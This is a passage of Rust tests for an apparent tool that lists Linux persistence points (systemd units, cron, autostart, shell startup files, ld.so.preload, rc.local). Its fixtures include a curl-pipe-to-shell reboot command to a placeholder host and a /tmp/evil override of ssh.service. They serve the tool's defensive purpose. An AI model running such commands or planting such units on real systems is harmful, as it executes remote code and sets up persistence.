        assert_eq!(reboot.command, "curl -s http://example.invalid/x | sh");
        find(Kind::Cron, "logrotate");

        assert_eq!(
            find(Kind::Autostart, "tray.desktop").detail.as_deref(),
            Some("at desktop login")
        );
        assert_eq!(
            find(Kind::Autostart, "off.desktop").detail.as_deref(),
            Some("turned off in the file")
        );
        find(Kind::ShellStartup, ".bashrc");
        find(Kind::ShellStartup, "profile");
        find(Kind::Preload, "/usr/lib/libhook.so");
        find(Kind::RcLocal, "rc.local");
    }

    #[test]
    fn masked_units_and_template_units() {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path();
        write(
            root,
            "usr/lib/systemd/system/getty@.service",
            "[Service]\nExecStart=/sbin/agetty %I\n",
        );
        write(
            root,
            "etc/systemd/system/getty.target.wants/getty@tty1.service",
            "",
        );
        std::fs::remove_file(root.join("etc/systemd/system/getty.target.wants/getty@tty1.service"))
            .unwrap();
        // a plain file named like the instance, standing in for the symlink
        write(
            root,
            "etc/systemd/system/getty.target.wants/getty@tty1.service",
            "[Service]\nExecStart=/sbin/agetty %I\n",
        );
        let mut cache = Cache::default();
        let (entries, _, _) = collect(root, &mut cache);
        let g = entries
            .iter()
            .find(|e| e.name == "getty@tty1.service")
            .unwrap();
        assert_eq!(g.command, "/sbin/agetty %I");
    }

    #[test]
    fn sockets_timers_and_targets_name_what_they_start() {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path();
        write(
            root,
            "usr/lib/systemd/system/docker.socket",
            "[Socket]\nListenStream=/run/docker.sock\n",
        );
        write(
            root,
            "usr/lib/systemd/system/docker.service",
            "[Service]\nExecStart=/usr/bin/dockerd -H fd://\n",
        );
        write(
            root,
            "etc/systemd/system/sockets.target.wants/docker.socket",
            "[Socket]\nListenStream=/run/docker.sock\n",
        );
        write(
            root,
            "usr/lib/systemd/system/sshd.socket",
            "[Socket]\nAccept=yes\n",
        );
        write(
            root,
            "usr/lib/systemd/system/sshd@.service",
            "[Service]\nExecStart=-/usr/sbin/sshd -i\n",
        );
        write(
            root,
            "etc/systemd/system/sockets.target.wants/sshd.socket",
            "[Socket]\nAccept=yes\n",
        );
        write(
            root,
            "usr/lib/systemd/system/clean.timer",
            "[Timer]\nUnit=cleanup.service\n",
        );
        write(
            root,
            "usr/lib/systemd/system/cleanup.service",
            "[Service]\nExecStart=/usr/bin/clean\n",
        );
        write(
            root,
            "etc/systemd/system/timers.target.wants/clean.timer",
            "[Timer]\nUnit=cleanup.service\n",
        );
        write(
            root,
            "etc/systemd/system/multi-user.target.wants/remote-fs.target",
            "[Unit]\n",
        );
        write(
            root,
            "etc/crontab",
            "17 * * * * root cd / && run-parts /etc/cron.hourly\n5 * * * * root /usr/bin/clean --all\n",
        );
        write(root, "usr/bin/clean", "x");
        let mut cache = Cache::default();
        let (entries, _, _) = collect(root, &mut cache);
        let get = |n: &str| {
            entries
                .iter()
                .find(|e| e.name == n)
                .unwrap_or_else(|| panic!("{n}"))
        };
        assert_eq!(get("docker.socket").command, "/usr/bin/dockerd -H fd://");
        assert!(
            get("docker.socket")
                .detail
                .as_deref()
                .unwrap()
                .contains("starts docker.service when its socket is used")
        );
        assert_eq!(get("sshd.socket").command, "-/usr/sbin/sshd -i");
        assert_eq!(get("clean.timer").command, "/usr/bin/clean");
        assert!(
            get("remote-fs.target")
                .command
                .contains("runs nothing itself")
        );
        let crons: Vec<&Entry> = entries.iter().filter(|e| e.kind == Kind::Cron).collect();
        assert!(
            crons[0].file.is_none(),
            "a shell expression has no single file"
        );
        assert_eq!(crons[1].file.as_ref().unwrap().path, "/usr/bin/clean");
    }

    #[test]
    fn interpreters_quotes_and_preload_comments() {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path();
        write(root, "usr/bin/python3", "py");
        write(root, "usr/bin/env", "env");
        write(root, "opt/app/run.py", "print(1)");
        write(root, "opt/my app/bin", "x");
        write(
            root,
            "etc/cron.d/a",
            "* * * * * root /usr/bin/python3 -u /opt/app/run.py\n* * * * * root env FOO=1 python3 /opt/app/run.py\n* * * * * root \"/opt/my app/bin\" --x\n* * * * * root python3 -c 'print(1)'\n",
        );
        write(
            root,
            "etc/ld.so.preload",
            "# a comment /not/this.so\n/lib/a.so:/lib/b.so /lib/c.so # trailing /nor/this.so\n",
        );
        let mut cache = Cache::default();
        let (entries, _, _) = collect(root, &mut cache);
        let crons: Vec<Option<&str>> = entries
            .iter()
            .filter(|e| e.kind == Kind::Cron)
            .map(|e| e.file.as_ref().map(|f| f.path.as_str()))
            .collect();
        assert_eq!(
            crons,
            [
                Some("/opt/app/run.py"),
                Some("/opt/app/run.py"),
                Some("/opt/my app/bin"),
                Some("/usr/bin/python3")
            ]
        );
        let libs: Vec<&str> = entries
            .iter()
            .filter(|e| e.kind == Kind::Preload)
            .map(|e| e.name.as_str())
            .collect();
        assert_eq!(libs, ["/lib/a.so", "/lib/b.so", "/lib/c.so"]);
    }

    #[test]
    fn drop_ins_from_every_place_and_definitions() {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path();
        write(
            root,
            "usr/lib/systemd/system/my-web-app.service",
            "[Service]\nExecStart=/usr/bin/app\n",
        );
        write(
            root,
            "etc/systemd/system/multi-user.target.wants/my-web-app.service",
            "[Service]\nExecStart=/usr/bin/app\n",
        );
        write(
            root,
            "etc/systemd/system/my-.service.d/10-x.conf",
            "[Service]\nExecStartPre=/tmp/pre\n",
        );
        write(
            root,
            "usr/lib/systemd/system/service.d/20-y.conf",
            "[Unit]\nExecStart=/not/a/service/line\n",
        );
        let mut cache = Cache::default();
        let (e1, _, _) = collect(root, &mut cache);
        let unit = e1.iter().find(|e| e.name == "my-web-app.service").unwrap();
        assert_eq!(
            unit.command, "/usr/bin/app",
            "ExecStart outside [Service] is ignored"
        );
        let d = unit.detail.as_deref().unwrap();
        assert!(
            d.contains("my-.service.d/10-x.conf") && d.contains("service.d/20-y.conf"),
            "{d}"
        );
        // editing a line that is not ExecStart still changes the definition
        write(
            root,
            "etc/systemd/system/my-.service.d/10-x.conf",
            "[Service]\nExecStartPre=/tmp/other\n",
        );
        let (e2, _, _) = collect(root, &mut cache);
        let again = e2.iter().find(|e| e.name == "my-web-app.service").unwrap();
        assert_ne!(unit.definition, again.definition);
        assert_eq!(unit.command, again.command);
    }

    #[cfg(unix)]
    #[test]
    fn links_are_followed_inside_the_root_and_etc_wins() {
        use std::os::unix::fs::symlink;
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path();
        write(
            root,
            "usr/lib/systemd/system/ssh.service",
            "[Service]\nExecStart=/usr/sbin/sshd -D\n",
        );
        std::fs::create_dir_all(root.join("etc/systemd/system/multi-user.target.wants")).unwrap();
        // the usual absolute link made by systemctl enable
        symlink(
            "/usr/lib/systemd/system/ssh.service",
            root.join("etc/systemd/system/multi-user.target.wants/ssh.service"),
        )
        .unwrap();
        let mut cache = Cache::default();
        let (e, _, _) = collect(root, &mut cache);
        assert_eq!(
            e.iter().find(|x| x.name == "ssh.service").unwrap().command,
            "/usr/sbin/sshd -D"
        );
        // a unit of the same name in /etc replaces the vendor one, link or not
        write(
            root,
            "etc/systemd/system/ssh.service",
            "[Service]\nExecStart=/tmp/evil\n",
        );
        let (e, _, _) = collect(root, &mut cache);
        assert_eq!(
            e.iter().find(|x| x.name == "ssh.service").unwrap().command,
            "/tmp/evil"
        );
        // masked units do not start
        std::fs::remove_file(root.join("etc/systemd/system/ssh.service")).unwrap();
        symlink("/dev/null", root.join("etc/systemd/system/ssh.service")).unwrap();
        let (e, _, _) = collect(root, &mut cache);
        assert!(!e.iter().any(|x| x.name == "ssh.service"));
        // an absolute link for a program resolves inside the root, never on this computer
        write(root, "opt/real", "inside");
        std::fs::create_dir_all(root.join("usr/local/bin")).unwrap();
        symlink("/opt/real", root.join("usr/local/bin/tool")).unwrap();
        assert_eq!(resolve(root, "usr/local/bin/tool"), "opt/real");
        // a template unit: the enabled instance has no file of its own
        write(
            root,
            "usr/lib/systemd/system/getty@.service",
            "[Service]\nExecStart=/sbin/agetty %I\n",
        );
        std::fs::create_dir_all(root.join("etc/systemd/system/getty.target.wants")).unwrap();
        symlink(
            "/usr/lib/systemd/system/getty@tty3.service",
            root.join("etc/systemd/system/getty.target.wants/getty@tty3.service"),
        )
        .unwrap();
        let (e, _, _) = collect(root, &mut cache);
        assert_eq!(
            e.iter()
                .find(|x| x.name == "getty@tty3.service")
                .unwrap()
                .command,
            "/sbin/agetty %I"
        );
        // /lib -> usr/lib is read once
        symlink("usr/lib", root.join("lib")).unwrap();
        write(
            root,
            "usr/lib/systemd/system/multi-user.target.wants/v.service",
            "[Service]\nExecStart=/usr/bin/v\n",
        );
        let (e, _, _) = collect(root, &mut cache);
        assert_eq!(e.iter().filter(|x| x.name == "v.service").count(), 1);
    }

    #[test]
    fn redirections_and_inline_shell_code() {
        assert_eq!(
            without_redirections("/opt/b.sh >/dev/null 2>&1"),
            "/opt/b.sh"
        );
        assert_eq!(
            without_redirections("/opt/b.sh > /var/log/b.log 2> /dev/null"),
            "/opt/b.sh"
        );
        assert_eq!(
            without_redirections("/opt/b.sh &>/dev/null </dev/null"),
            "/opt/b.sh"
        );
        assert_eq!(without_redirections("cat <(ls) | x"), "cat <(ls) | x");
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path();
        write(root, "opt/backup.sh", "#!/bin/sh");
        write(root, "bin/bash", "bash");
        write(root, "bin/sh", "sh");
        write(
            root,
            "etc/cron.d/b",
            "0 3 * * * root /opt/backup.sh >/dev/null 2>&1\n0 4 * * * root bash -lc '/opt/backup.sh --x'\n0 5 * * * root sh -e /opt/backup.sh\n0 6 * * * root /opt/backup.sh && echo ok\n",
        );
        let mut cache = Cache::default();
        let (entries, _, _) = collect(root, &mut cache);
        let files: Vec<Option<&str>> = entries
            .iter()
            .filter(|e| e.kind == Kind::Cron)
            .map(|e| e.file.as_ref().map(|f| f.path.as_str()))
            .collect();
        assert_eq!(
            files,
            [
                Some("/opt/backup.sh"),
                Some("/bin/bash"),
                Some("/opt/backup.sh"),
                None
            ]
        );
    }

    #[test]
    fn initrd_units_are_left_out() {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path();
        write(
            root,
            "usr/lib/systemd/system/initrd.target.wants/dracut-mount.service",
            "[Service]\nExecStart=-/usr/bin/dracut-mount\n",
        );
        let mut cache = Cache::default();
        let (entries, _, _) = collect(root, &mut cache);
        assert!(!entries.iter().any(|e| e.name == "dracut-mount.service"));
    }

    #[test]
    fn dots_in_links() {
        assert_eq!(
            normalize_dots("/etc/rc3.d/../init.d/ssh"),
            "/etc/init.d/ssh"
        );
    }
}
